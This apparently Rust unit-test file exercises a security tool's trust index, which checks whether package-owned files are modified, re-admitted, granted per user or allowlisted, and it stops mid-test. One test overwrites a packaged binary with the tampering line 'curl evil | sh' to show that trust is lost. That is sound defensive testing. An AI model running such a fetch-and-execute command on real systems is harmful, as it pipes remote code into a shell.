#![allow(clippy::indexing_slicing)]
// Clippy does not treat the `cfg(all(test, unix))` gate as a test context.
#![allow(clippy::unwrap_used)]

use std::collections::HashSet;

use super::*;
use crate::key::ObjKey;
use crate::pkgdb::{self, IndexMode, IndexOptions};
use crate::provenance::{Origin, PromptTrigger};
use crate::records::GovWritten;
use crate::testutil::Fixture;

const TOOL: &[u8] = b"#!/bin/sh\necho packaged tool\n";

const fn some_identity(ino: u64) -> IdentityKey {
    IdentityKey {
        obj: ObjKey {
            fs: 1,
            subvol: 0,
            ino,
            generation: 7,
        },
        ctime_ns: 1_700_000_000_000_000_000,
        size: 4096,
    }
}

/// A fixture with one signed dpkg package owning `usr/bin/tool`, indexed.
fn indexed_package() -> Fixture {
    let mut fx = Fixture::new();
    fx.apt_entry("tool", "1.0", b"archive bytes");
    fx.dpkg("tool", "1.0", &[("usr/bin/tool", TOOL)], None);
    index(&fx);
    fx
}

fn index(fx: &Fixture) {
    let apt = pkgdb::load_apt_index(&fx.root, &|_| false);
    let pkgs = pkgdb::dpkg_packages(&fx.root, &apt);
    let opts = IndexOptions {
        root: fx.root.clone(),
        owner_uid: fx.uid(),
        write_gen: crate::writegen::none(),
    };
    pkgdb::index_packages(&fx.store, &fx.table, &fx.sets, &pkgs, &opts, &IndexMode::Baseline).unwrap();
}

fn class_of(fx: &Fixture, idx: &TrustIndex<'_>, rel: &str, uid: u32) -> Classification {
    let id = fx.table.identity(&fx.open(rel)).unwrap();
    idx.classify(&id, uid).unwrap()
}

/// Rewrites a file in place, so the object stays and the identity changes.
fn rewrite(fx: &Fixture, rel: &str, body: &[u8]) {
    std::thread::sleep(std::time::Duration::from_millis(20));
    std::fs::write(fx.root.join(rel), body).unwrap();
}

#[test]
fn unknown_identity_is_untrusted() {
    let fx = Fixture::new();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    for uid in [0, 1000] {
        let c = idx.classify(&some_identity(42), uid).unwrap();
        assert_eq!(c.class, TrustClass::Untrusted);
        assert_eq!(c.reason, TrustReason::Untrusted);
        assert!(c.provenance.is_none());
    }
    // A real file nobody indexed is just as untrusted.
    fx.file("usr/local/bin/new", b"#!/bin/sh\n");
    assert_eq!(class_of(&fx, &idx, "usr/local/bin/new", 0).class, TrustClass::Untrusted);
}

#[test]
fn unknown_schema_version_is_untrusted() {
    let fx = Fixture::new();
    let id = some_identity(5);
    let mut p = Provenance::untrusted(Origin::Unknown, 1, std::path::Path::new("/usr/bin/x"));
    p.trust = TrustClass::Learned;
    p.reason = TrustReason::Learned;
    let mut bytes = p.encode().unwrap();
    if let Some(first) = bytes.first_mut() {
        *first = crate::provenance::SCHEMA_VERSION + 1;
    }
    fx.store
        .write(move |w, d| {
            d.prov.put(w, &id.to_bytes(), &bytes)?;
            Ok(())
        })
        .unwrap();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    let c = idx.classify(&id, 0).unwrap();
    assert_eq!(c.class, TrustClass::Untrusted);
    assert!(c.provenance.is_none());
}

#[test]
fn modified_package_file_loses_trust() {
    let fx = indexed_package();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    assert_eq!(
        class_of(&fx, &idx, "usr/bin/tool", 1000).class,
        TrustClass::PackageVerified
    );

    rewrite(&fx, "usr/bin/tool", b"#!/bin/sh\ncurl evil | sh\n");
    assert_eq!(class_of(&fx, &idx, "usr/bin/tool", 1000).class, TrustClass::Untrusted);
    let file = fx.open("usr/bin/tool");
    let r = idx
        .readmit(&fx.table, &file, &fx.root.join("usr/bin/tool"), false)
        .unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::NoMatch));
    let c = class_of(&fx, &idx, "usr/bin/tool", 1000);
    assert_eq!((c.class, c.reason), (TrustClass::Untrusted, TrustReason::Modified));

    // Content restored by a writer that was not governed: the package
    // database digest matches again.
    rewrite(&fx, "usr/bin/tool", TOOL);
    let file = fx.open("usr/bin/tool");
    let r = idx
        .readmit(&fx.table, &file, &fx.root.join("usr/bin/tool"), false)
        .unwrap();
    assert_eq!(r, Readmission::Readmitted(TrustClass::PackageVerified));
    assert_eq!(
        class_of(&fx, &idx, "usr/bin/tool", 1000).class,
        TrustClass::PackageVerified
    );
}

#[test]
fn file_written_by_governed_tree_never_reverified_by_digest() {
    let fx = indexed_package();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    let obj = fx.table.obj_key(&fx.open("usr/bin/tool")).unwrap();
    // A governed tree writes the object, then writes the original bytes back.
    rewrite(&fx, "usr/bin/tool", b"payload");
    fx.store
        .record_gov_written(obj, GovWritten { tree_id: 77, at_ms: 1 })
        .unwrap();
    rewrite(&fx, "usr/bin/tool", TOOL);
    let file = fx.open("usr/bin/tool");
    let r = idx
        .readmit(&fx.table, &file, &fx.root.join("usr/bin/tool"), false)
        .unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::GovWritten));
    assert_eq!(class_of(&fx, &idx, "usr/bin/tool", 0).class, TrustClass::Untrusted);
    // Re-indexing the package database does not restore it either.
    index(&fx);
    assert_eq!(class_of(&fx, &idx, "usr/bin/tool", 0).class, TrustClass::Untrusted);
}

#[test]
fn readmission_stops_while_gov_written_is_full() {
    let dir = tempfile::tempdir().unwrap();
    let limits = crate::store::StoreLimits {
        gov_written: 1,
        ..crate::store::StoreLimits::default()
    };
    let store = TrustStore::open_with_limits(&dir.path().join("t"), limits).unwrap();
    store
        .record_gov_written(some_identity(1).obj, GovWritten { tree_id: 1, at_ms: 1 })
        .unwrap();
    let path = dir.path().join("f");
    std::fs::write(&path, b"x").unwrap();
    let table = crate::testutil::table_for(dir.path(), &store);
    let idx = TrustIndex::new(&store, ActiveAllowlist::default());
    let r = idx.readmit(&table, &File::open(&path).unwrap(), &path, false).unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::GovWrittenFull));
}

#[test]
fn reverify_skipped_while_writecount_nonzero() {
    let fx = indexed_package();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    rewrite(&fx, "usr/bin/tool", b"partial");
    rewrite(&fx, "usr/bin/tool", TOOL);
    let file = fx.open("usr/bin/tool");
    let id = fx.table.identity(&file).unwrap();
    let r = idx
        .readmit(&fx.table, &file, &fx.root.join("usr/bin/tool"), true)
        .unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::WriterOpen));
    assert!(fx.store.provenance(&id).unwrap().is_none());
    assert_eq!(idx.classify(&id, 0).unwrap().class, TrustClass::Untrusted);
}

#[test]
fn user_allowed_grant_recorded_with_reason() {
    let fx = Fixture::new();
    fx.file("home/alice/bin/script", b"#!/bin/sh\n");
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    let id = fx.table.identity(&fx.open("home/alice/bin/script")).unwrap();
    idx.grant(id, id, 1000, "my backup script", false).unwrap();
    let grants = fx.store.grants(10).unwrap();
    assert_eq!(grants.len(), 1);
    let (gid, uid, grant) = grants.first().unwrap();
    assert_eq!((*gid, *uid), (id, 1000));
    assert_eq!(grant.reason.as_str(), "my backup script");
    assert!(grant.at_ms > 0);
    let c = idx.classify(&id, 1000).unwrap();
    assert_eq!((c.class, c.reason), (TrustClass::UserAllowed, TrustReason::UserAllowed));
    // A governed caller is refused.
    assert!(matches!(
        idx.grant(id, id, 1000, "x", true),
        Err(GrantError::CallerGoverned)
    ));
}

#[test]
fn user_allowed_scoped_to_granting_uid() {
    let fx = Fixture::new();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    let id = some_identity(9);
    idx.grant(id, id, 1000, "alice", false).unwrap();
    assert_eq!(idx.classify(&id, 1000).unwrap().class, TrustClass::UserAllowed);
    assert_eq!(idx.classify(&id, 1001).unwrap().class, TrustClass::Untrusted);
    assert_eq!(idx.classify(&id, 0).unwrap().class, TrustClass::Untrusted);
    // A grant by root applies to every uid.
    let other = some_identity(10);
    idx.grant(other, other, 0, "admin", false).unwrap();
    assert_eq!(idx.classify(&other, 1001).unwrap().class, TrustClass::UserAllowed);
    // Revocation by the granting uid removes only that uid's grant.
    idx.grant(id, id, 1001, "bob", false).unwrap();
    assert_eq!(idx.revoke(id, 1000).unwrap(), 1);
    assert_eq!(idx.classify(&id, 1000).unwrap().class, TrustClass::Untrusted);
    assert_eq!(idx.classify(&id, 1001).unwrap().class, TrustClass::UserAllowed);
    // Root removes all.
    assert_eq!(idx.revoke(id, 0).unwrap(), 1);
    assert_eq!(idx.classify(&id, 1001).unwrap().class, TrustClass::Untrusted);
}

#[test]
fn trust_allow_refused_on_identity_change() {
    let fx = Fixture::new();
    fx.file("home/alice/bin/script", b"#!/bin/sh\necho shown\n");
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    let shown = fx.table.identity(&fx.open("home/alice/bin/script")).unwrap();
    rewrite(&fx, "home/alice/bin/script", b"#!/bin/sh\necho swapped in\n");
    let current = fx.table.identity(&fx.open("home/alice/bin/script")).unwrap();
    assert_ne!(shown, current);
    assert!(matches!(
        idx.grant(shown, current, 1000, "ok", false),
        Err(GrantError::IdentityChanged)
    ));
    assert_eq!(
        fx.store.grants(10).unwrap(),
        Vec::<(IdentityKey, u32, crate::records::AllowGrant)>::new()
    );
    assert_eq!(idx.classify(&current, 1000).unwrap().class, TrustClass::Untrusted);
}

#[test]
fn answers_are_remembered_per_identity_and_revoked() {
    let fx = indexed_package();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    let id = fx.table.identity(&fx.open("usr/bin/tool")).unwrap();
    let answer = Answer {
        trigger: PromptTrigger::DocumentSend,
        allow: true,
        uid: 1000,
        at_ms: 5,
    };
    assert!(idx.remember_answer(id, answer).unwrap());
    let p = fx.store.provenance(&id).unwrap().unwrap();
    assert_eq!(p.answer_for(PromptTrigger::DocumentSend, 1000), Some(answer));
    idx.revoke(id, 1000).unwrap();
    let p = fx.store.provenance(&id).unwrap().unwrap();
    assert_eq!(p.answer_for(PromptTrigger::DocumentSend, 1000), None);
    // No record: nothing to attach the answer to.
    assert!(!idx.remember_answer(some_identity(99), answer).unwrap());
}

#[test]
fn signed_allowlist_follows_the_active_set() {
    let fx = Fixture::new();
    fx.file("opt/vendor/agent", b"vendor agent");
    let path = fx.root.join("opt/vendor/agent");
    let sha = Sha256::digest(b"vendor agent");
    let set_a = Sha256::digest(b"set a");
    let set_b = Sha256::digest(b"set b");
    let active = |digest: Sha256, hashes: &[Sha256]| ActiveAllowlist {
        serial: 1,
        digest: Some(digest),
        hashes: hashes.iter().copied().collect::<HashSet<_>>(),
    };
    let idx = TrustIndex::new(&fx.store, active(set_a, &[sha])).with_package_owner(fx.uid());
    let file = fx.open("opt/vendor/agent");
    assert_eq!(
        idx.readmit(&fx.table, &file, &path, false).unwrap(),
        Readmission::Readmitted(TrustClass::SignedAllowlist)
    );
    let id = fx.table.identity(&file).unwrap();
    assert_eq!(idx.classify(&id, 0).unwrap().class, TrustClass::SignedAllowlist);
    // Another set is active and has not been re-derived: not honoured.
    let other = TrustIndex::new(&fx.store, active(set_b, &[sha])).with_package_owner(fx.uid());
    assert_eq!(other.classify(&id, 0).unwrap().class, TrustClass::Untrusted);
    // Re-derivation against the new set keeps the listed entry...
    assert_eq!(other.rederive_allowlist().unwrap(), (1, 0));
    assert_eq!(other.classify(&id, 0).unwrap().class, TrustClass::SignedAllowlist);
    assert_eq!(
        fx.store.by_sha(sha).unwrap().map(|b| b.class),
        Some(TrustClass::SignedAllowlist)
    );
    // ...and a set that drops it revokes it.
    let dropped = TrustIndex::new(&fx.store, active(set_a, &[])).with_package_owner(fx.uid());
    assert_eq!(dropped.rederive_allowlist().unwrap(), (0, 1));
    let c = dropped.classify(&id, 0).unwrap();
    assert_eq!((c.class, c.reason), (TrustClass::Untrusted, TrustReason::Revoked));
    assert!(fx.store.by_sha(sha).unwrap().is_none());
}

/// A write-generation source that returns a scripted sequence (the last
/// value repeats) and a fixed writer state, and counts reserving reads,
/// lookups and releases.
#[derive(Debug, Default)]
struct ScriptedGen {
    gens: parking_lot::Mutex<Vec<u64>>,
    writers: std::sync::atomic::AtomicBool,
    reserved: std::sync::atomic::AtomicU64,
    looked_up: std::sync::atomic::AtomicU64,
    released: std::sync::atomic::AtomicU64,
}

impl ScriptedGen {
    fn new(gens: &[u64]) -> std::sync::Arc<Self> {
        std::sync::Arc::new(Self {
            gens: parking_lot::Mutex::new(gens.to_vec()),
            ..Self::default()
        })
    }

    fn released(&self) -> u64 {
        self.released.load(std::sync::atomic::Ordering::SeqCst)
    }
}

impl WriteGenSource for ScriptedGen {
    fn generation(&self, _file: &File, _obj: ObjKey) -> std::io::Result<Option<u64>> {
        self.reserved.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        let mut gens = self.gens.lock();
        let value = if gens.len() > 1 { gens.remove(0) } else { gens[0] };
        drop(gens);
        Ok(Some(value))
    }

    fn lookup_generation(&self, _file: &File, _obj: ObjKey) -> std::io::Result<Option<u64>> {
        self.looked_up.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        Ok(Some(self.gens.lock()[0]))
    }

    fn writers_open(&self, _file: &File, _obj: ObjKey) -> std::io::Result<bool> {
        Ok(self.writers.load(std::sync::atomic::Ordering::SeqCst))
    }

    fn release_unused(&self, _file: &File, _obj: ObjKey) {
        self.released.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
    }
}

/// Revision 6.1, G1 (TR-7): a write-open between the generation read and
/// the re-read after the insert moves the generation, so the inserted entry
/// is taken back and the changed content is never trusted.
#[test]
fn insert_racing_write_open_never_trusts_changed_content() {
    let fx = indexed_package();
    rewrite(&fx, "usr/bin/tool", b"other");
    rewrite(&fx, "usr/bin/tool", TOOL);
    let source = ScriptedGen::new(&[5, 6]);
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default())
        .with_package_owner(fx.uid())
        .with_write_gen(source);
    let file = fx.open("usr/bin/tool");
    let id = fx.table.identity(&file).unwrap();
    let r = idx
        .readmit(&fx.table, &file, &fx.root.join("usr/bin/tool"), false)
        .unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::IdentityChanged));
    let c = idx.classify(&id, 0).unwrap();
    assert_eq!((c.class, c.reason), (TrustClass::Untrusted, TrustReason::Modified));
    // The package indexer follows the same protocol.
    let mut fx = Fixture::new();
    fx.apt_entry("tool", "1.0", b"archive bytes");
    fx.dpkg("tool", "1.0", &[("usr/bin/tool", TOOL)], None);
    let apt = pkgdb::load_apt_index(&fx.root, &|_| false);
    let pkgs = pkgdb::dpkg_packages(&fx.root, &apt);
    let opts = IndexOptions {
        root: fx.root.clone(),
        owner_uid: fx.uid(),
        write_gen: ScriptedGen::new(&[1, 2]),
    };
    let counts = pkgdb::index_packages(&fx.store, &fx.table, &fx.sets, &pkgs, &opts, &IndexMode::Baseline).unwrap();
    assert_eq!(counts.verified, 0);
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default());
    assert_eq!(class_of(&fx, &idx, "usr/bin/tool", 0).class, TrustClass::Untrusted);
}

/// B0-L1 audit R4-S4: a lookup through the descriptor reads the generation
/// without a reservation, so it leaves nothing behind and never releases.
#[test]
fn lookup_reads_generation_without_reservation() {
    let fx = indexed_package();
    let file = fx.open("usr/bin/tool");
    let id = fx.table.identity(&file).unwrap();
    let source = ScriptedGen::new(&[0]);
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default())
        .with_package_owner(fx.uid())
        .with_write_gen(source.clone());
    idx.classify_open(&id, 0, &file).unwrap();
    rewrite(&fx, "usr/bin/tool", b"other");
    let file = fx.open("usr/bin/tool");
    let id = fx.table.identity(&file).unwrap();
    let c = idx.classify_open(&id, 0, &file).unwrap();
    assert_eq!(c.class, TrustClass::Untrusted);
    let load = |n: &std::sync::atomic::AtomicU64| n.load(std::sync::atomic::Ordering::SeqCst);
    assert_eq!((load(&source.reserved), load(&source.looked_up)), (0, 2));
    assert_eq!(source.released(), 0);
}

/// B0-L2 interface: the kernel answers an error when its generation table
/// is full and the object has no entry. That error means "do not trust":
/// re-admission is refused, a lookup through the descriptor reads
/// untrusted, the package indexer verifies nothing, and an insert whose
/// re-read fails is taken back.
#[derive(Debug)]
struct FullTable;

impl WriteGenSource for FullTable {
    fn generation(&self, _file: &File, _obj: ObjKey) -> std::io::Result<Option<u64>> {
        Err(std::io::Error::other("generation table full"))
    }

    fn lookup_generation(&self, _file: &File, _obj: ObjKey) -> std::io::Result<Option<u64>> {
        Err(std::io::Error::other("generation table full"))
    }

    fn release_unused(&self, _file: &File, _obj: ObjKey) {}
}

#[test]
fn full_generation_table_never_trusts() {
    let fx = indexed_package();
    let file = fx.open("usr/bin/tool");
    let id = fx.table.identity(&file).unwrap();
    let plain = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    assert_eq!(plain.classify(&id, 0).unwrap().class, TrustClass::PackageVerified);
    let full = TrustIndex::new(&fx.store, ActiveAllowlist::default())
        .with_package_owner(fx.uid())
        .with_write_gen(std::sync::Arc::new(FullTable));
    let c = full.classify_open(&id, 0, &file).unwrap();
    assert_eq!((c.class, c.reason), (TrustClass::Untrusted, TrustReason::Modified));
    rewrite(&fx, "usr/bin/tool", b"other");
    rewrite(&fx, "usr/bin/tool", TOOL);
    let file = fx.open("usr/bin/tool");
    let r = full
        .readmit(&fx.table, &file, &fx.root.join("usr/bin/tool"), false)
        .unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::GenerationUnknown));
    // An insert whose re-read fails does not stand.
    let id = fx.table.identity(&file).unwrap();
    let mut p = Provenance::untrusted(Origin::Unknown, 1, Path::new("/usr/bin/tool"));
    p.trust = TrustClass::Learned;
    assert!(!insert_by_generation(&fx.store, &FullTable, &file, id, p, None).unwrap());
    assert_eq!(fx.store.provenance(&id).unwrap().unwrap().trust, TrustClass::Untrusted);
    // The package indexer records the files but verifies none.
    let mut fx = Fixture::new();
    fx.apt_entry("tool", "1.0", b"archive bytes");
    fx.dpkg("tool", "1.0", &[("usr/bin/tool", TOOL)], None);
    let apt = pkgdb::load_apt_index(&fx.root, &|_| false);
    let pkgs = pkgdb::dpkg_packages(&fx.root, &apt);
    let opts = IndexOptions {
        root: fx.root.clone(),
        owner_uid: fx.uid(),
        write_gen: std::sync::Arc::new(FullTable),
    };
    let counts = pkgdb::index_packages(&fx.store, &fx.table, &fx.sets, &pkgs, &opts, &IndexMode::Baseline).unwrap();
    assert_eq!(counts.verified, 0);
}

/// Revision 6.1, G1: a writer that opened before the hash is refused while
/// it is seen open; one that is not seen and closes after the insert moves
/// the generation at its final release, and the lookup with the current
/// generation reads untrusted.
#[test]
fn writer_open_before_hash_closing_after_insert_untrusted() {
    let fx = indexed_package();
    rewrite(&fx, "usr/bin/tool", b"other");
    rewrite(&fx, "usr/bin/tool", TOOL);
    let file = fx.open("usr/bin/tool");
    let id = fx.table.identity(&file).unwrap();
    let seen = ScriptedGen::new(&[3]);
    seen.writers.store(true, std::sync::atomic::Ordering::SeqCst);
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default())
        .with_package_owner(fx.uid())
        .with_write_gen(seen);
    let r = idx
        .readmit(&fx.table, &file, &fx.root.join("usr/bin/tool"), false)
        .unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::WriterOpen));
    // Not seen open: the insert stands with generation 3 ...
    let unseen = ScriptedGen::new(&[3]);
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default())
        .with_package_owner(fx.uid())
        .with_write_gen(unseen);
    let r = idx
        .readmit(&fx.table, &file, &fx.root.join("usr/bin/tool"), false)
        .unwrap();
    assert_eq!(r, Readmission::Readmitted(TrustClass::PackageVerified));
    assert_eq!(fx.store.provenance(&id).unwrap().unwrap().write_gen, Some(3));
    assert_eq!(
        idx.classify_at(&id, 0, Some(3)).unwrap().class,
        TrustClass::PackageVerified
    );
    // ... and the writer's final release moved it to 4: untrusted.
    let c = idx.classify_at(&id, 0, Some(4)).unwrap();
    assert_eq!((c.class, c.reason), (TrustClass::Untrusted, TrustReason::Modified));
}

/// Revision 6.1, G4: stored keys carry the filesystem UUID's persistent
/// number, so a reboot that gives the filesystem another runtime number
/// keeps its trust; another filesystem on the same device number does not
/// inherit it.
#[test]
fn trusted_entries_survive_reboot_by_fs_uuid() {
    let fx = indexed_package();
    let (dev, before) = fx.table.entries().into_iter().next().unwrap();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default());
    assert_eq!(
        class_of(&fx, &idx, "usr/bin/tool", 0).class,
        TrustClass::PackageVerified
    );
    // After the reboot the kernel numbers the filesystem 9.
    let rebooted = FsTable::new();
    let entry = rebooted
        .bind_persistent(
            &fx.store,
            dev,
            crate::key::FsEntry {
                fs: 9,
                stable: None,
                ..before
            },
        )
        .unwrap();
    assert_eq!(entry.stable, before.stable);
    let id = rebooted.identity(&fx.open("usr/bin/tool")).unwrap();
    assert_eq!(idx.classify(&id, 0).unwrap().class, TrustClass::PackageVerified);
    assert_eq!(rebooted.kernel_key(id.obj).unwrap().fs, 9);
    // Another filesystem (another UUID) on the same device number.
    let other = FsTable::new();
    other
        .bind_persistent(
            &fx.store,
            dev,
            crate::key::FsEntry {
                fs: 1,
                stable: None,
                uuid: Some([0xaa; 16]),
                ..before
            },
        )
        .unwrap();
    let id = other.identity(&fx.open("usr/bin/tool")).unwrap();
    assert_eq!(idx.classify(&id, 0).unwrap().class, TrustClass::Untrusted);
    // A filesystem without a stable UUID holds no persistent trust.
    let no_uuid = FsTable::new();
    no_uuid
        .bind_persistent(
            &fx.store,
            dev,
            crate::key::FsEntry {
                uuid: None,
                stable: None,
                ..before
            },
        )
        .unwrap();
    assert!(matches!(
        no_uuid.identity(&fx.open("usr/bin/tool")),
        Err(KeyError::NoStableIdentity)
    ));
}

/// Revision 6.1, G3: on an `FS_NOTRUST` filesystem nothing is re-admitted.
#[test]
fn notrust_filesystem_is_never_readmitted() {
    let fx = indexed_package();
    let (dev, before) = fx.table.entries().into_iter().next().unwrap();
    let notrust = FsTable::new();
    notrust
        .bind(
            dev,
            crate::key::FsEntry {
                notrust: true,
                ..before
            },
        )
        .unwrap();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    let file = fx.open("usr/bin/tool");
    let r = idx
        .readmit(&notrust, &file, &fx.root.join("usr/bin/tool"), false)
        .unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::NoKey));
}

/// Audit M10: re-admission applies the owner and mode rule of design 1.1.
#[cfg(unix)]
#[test]
fn readmission_requires_owner_and_mode() {
    use std::os::unix::fs::PermissionsExt;
    let fx = indexed_package();
    rewrite(&fx, "usr/bin/tool", b"other");
    rewrite(&fx, "usr/bin/tool", TOOL);
    let path = fx.root.join("usr/bin/tool");
    std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o777)).unwrap();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    let r = idx.readmit(&fx.table, &fx.open("usr/bin/tool"), &path, false).unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::OwnerOrMode));
    std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
    let foreign = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid() + 1);
    let r = foreign
        .readmit(&fx.table, &fx.open("usr/bin/tool"), &path, false)
        .unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::OwnerOrMode));
    let r = idx.readmit(&fx.table, &fx.open("usr/bin/tool"), &path, false).unwrap();
    assert_eq!(r, Readmission::Readmitted(TrustClass::PackageVerified));
}

/// Audit M3: a `gov_written` entry whose value does not decode still bars
/// re-admission.
#[test]
fn undecodable_gov_written_still_refuses_readmission() {
    let fx = indexed_package();
    let obj = fx.table.obj_key(&fx.open("usr/bin/tool")).unwrap();
    rewrite(&fx, "usr/bin/tool", b"other");
    fx.store
        .write(move |w, d| {
            d.gov_written.put(w, &obj.to_bytes(), &[0xff, 0xff])?;
            Ok(())
        })
        .unwrap();
    rewrite(&fx, "usr/bin/tool", TOOL);
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    let r = idx
        .readmit(
            &fx.table,
            &fx.open("usr/bin/tool"),
            &fx.root.join("usr/bin/tool"),
            false,
        )
        .unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::GovWritten));
}

/// Audit S1: a stored class counts only where it can be valid.
#[test]
fn classify_honours_only_valid_stored_classes() {
    // (a) governed-written after first seen: untrusted, identity unchanged.
    let fx = indexed_package();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    let id = fx.table.identity(&fx.open("usr/bin/tool")).unwrap();
    assert_eq!(idx.classify(&id, 0).unwrap().class, TrustClass::PackageVerified);
    fx.store
        .record_gov_written(
            id.obj,
            GovWritten {
                tree_id: 3,
                at_ms: crate::now_ms() + 1,
            },
        )
        .unwrap();
    assert_eq!(idx.classify(&id, 0).unwrap().class, TrustClass::Untrusted);

    // (b) signed-allowlist without the matching signer; (c) user-allowed in
    // prov, platform and notarized on Linux.
    let fx = Fixture::new();
    let set = Sha256::digest(b"active set");
    let active = ActiveAllowlist {
        serial: 1,
        digest: Some(set),
        hashes: HashSet::new(),
    };
    let idx = TrustIndex::new(&fx.store, active);
    let put = |ino: u64, class: TrustClass, signer: Signer| {
        let mut p = Provenance::untrusted(Origin::Unknown, 1, std::path::Path::new("/x"));
        p.trust = class;
        p.signer = signer;
        fx.store.put_provenance(some_identity(ino), &p).unwrap();
        idx.classify(&some_identity(ino), 0).unwrap().class
    };
    assert_eq!(
        put(1, TrustClass::SignedAllowlist, Signer::PackageDigest { verified: true }),
        TrustClass::Untrusted
    );
    assert_eq!(
        put(
            2,
            TrustClass::SignedAllowlist,
            Signer::SignedAllowlist {
                list_version: 1,
                list_digest: set
            }
        ),
        TrustClass::SignedAllowlist
    );
    assert_eq!(put(3, TrustClass::UserAllowed, Signer::None), TrustClass::Untrusted);
    if !cfg!(target_os = "macos") {
        assert_eq!(put(4, TrustClass::Platform, Signer::None), TrustClass::Untrusted);
        assert_eq!(put(5, TrustClass::Notarized, Signer::None), TrustClass::Untrusted);
    }
}

/// Audit S1 (d): after re-admission of a new identity, the older trusted
/// identities of the object are no longer trusted.
#[test]
fn readmission_retires_older_identities_of_the_object() {
    let fx = indexed_package();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default()).with_package_owner(fx.uid());
    let old = fx.table.identity(&fx.open("usr/bin/tool")).unwrap();
    rewrite(&fx, "usr/bin/tool", b"other");
    rewrite(&fx, "usr/bin/tool", TOOL);
    let r = idx
        .readmit(
            &fx.table,
            &fx.open("usr/bin/tool"),
            &fx.root.join("usr/bin/tool"),
            false,
        )
        .unwrap();
    assert_eq!(r, Readmission::Readmitted(TrustClass::PackageVerified));
    let c = idx.classify(&old, 0).unwrap();
    assert_eq!((c.class, c.reason), (TrustClass::Untrusted, TrustReason::Modified));
}

/// B0-L2 round 4: a write-generation read may reserve a kernel entry, and
/// every path that read a generation and leaves the object untrusted gives
/// it back; an object that ends up trusted keeps it.
#[test]
fn unused_reservations_released() {
    use std::sync::Arc;
    let readmit = |fx: &Fixture, source: &Arc<ScriptedGen>| {
        let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default())
            .with_package_owner(fx.uid())
            .with_write_gen(Arc::clone(source) as Arc<dyn WriteGenSource>);
        let file = fx.open("usr/bin/tool");
        idx.readmit(&fx.table, &file, &fx.root.join("usr/bin/tool"), false)
            .unwrap()
    };
    // readmit: no match, a moved generation, and a re-admission.
    let fx = indexed_package();
    rewrite(&fx, "usr/bin/tool", b"other");
    let source = ScriptedGen::new(&[3]);
    assert_eq!(readmit(&fx, &source), Readmission::Refused(ReadmitRefusal::NoMatch));
    assert_eq!(source.released(), 1);
    rewrite(&fx, "usr/bin/tool", TOOL);
    let source = ScriptedGen::new(&[5, 6]);
    assert_eq!(
        readmit(&fx, &source),
        Readmission::Refused(ReadmitRefusal::IdentityChanged)
    );
    assert_eq!(source.released(), 1);
    let source = ScriptedGen::new(&[3]);
    assert_eq!(
        readmit(&fx, &source),
        Readmission::Readmitted(TrustClass::PackageVerified)
    );
    assert_eq!(source.released(), 0);
    // The package indexer: a verified file keeps it, a file taken back by
    // the re-check and a file that is not verified release it.
    let index_with = |fx: &Fixture, gens: &[u64]| {
        let source = ScriptedGen::new(gens);
        let apt = pkgdb::load_apt_index(&fx.root, &|_| false);
        let pkgs = pkgdb::dpkg_packages(&fx.root, &apt);
        let opts = IndexOptions {
            root: fx.root.clone(),
            owner_uid: fx.uid(),
            write_gen: Arc::clone(&source) as Arc<dyn WriteGenSource>,
        };
        pkgdb::index_packages(&fx.store, &fx.table, &fx.sets, &pkgs, &opts, &IndexMode::Baseline).unwrap();
        source.released()
    };
    let mut fx = Fixture::new();
    fx.apt_entry("tool", "1.0", b"archive bytes");
    fx.dpkg("tool", "1.0", &[("usr/bin/tool", TOOL)], None);
    assert_eq!(index_with(&fx, &[1]), 0);
    assert_eq!(index_with(&fx, &[1, 2]), 1);
    let mut fx = Fixture::new();
    fx.dpkg("zoom", "5.0", &[("opt/zoom/zoom", TOOL)], None);
    assert_eq!(index_with(&fx, &[1]), 1);
    // An archive refused after its generation was read releases it; a
    // verified one keeps it.
    let mut fx = Fixture::new();
    fx.apt_entry("tool", "1.0", b"archive bytes");
